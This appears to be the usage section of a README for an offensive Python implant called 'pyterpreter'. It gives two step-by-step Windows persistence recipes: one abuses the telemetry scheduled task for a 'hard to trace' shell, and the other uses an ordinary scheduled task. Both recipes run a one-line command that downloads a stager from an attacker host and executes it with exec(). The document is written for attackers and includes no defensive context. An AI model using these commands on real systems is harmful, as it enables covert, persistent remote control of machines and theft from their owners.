# usage
Here is where the fun begins!  For now I don't have an initial infection vector, but here are a few scenarios below that I am using to test.

# Already have admin and want a hard to trace shell that's persistent?
1. make sure Python 3.8 from the windows store is installed
2. use this method: [here](https://www.trustedsec.com/blog/abusing-windows-telemetry-for-persistence/) to run the command ``python -c "import requests; r = requests.get('http://attackermachine:stagerport/pyterpreter.py'); exec(r.text)``
3. restart the telemetry broker task as mentioned in the above article

# Have a user shell and want to maintain persistence?
1. make sure python 3.8 is installed from the windows store
2. create a scheduled task to execute the following command ``python -c "import requests; r = requests.get('http://attackermachine:stagerport/pyterpreter.py'); exec(r.text)`` at what ever cadence you want.
3. profit!!
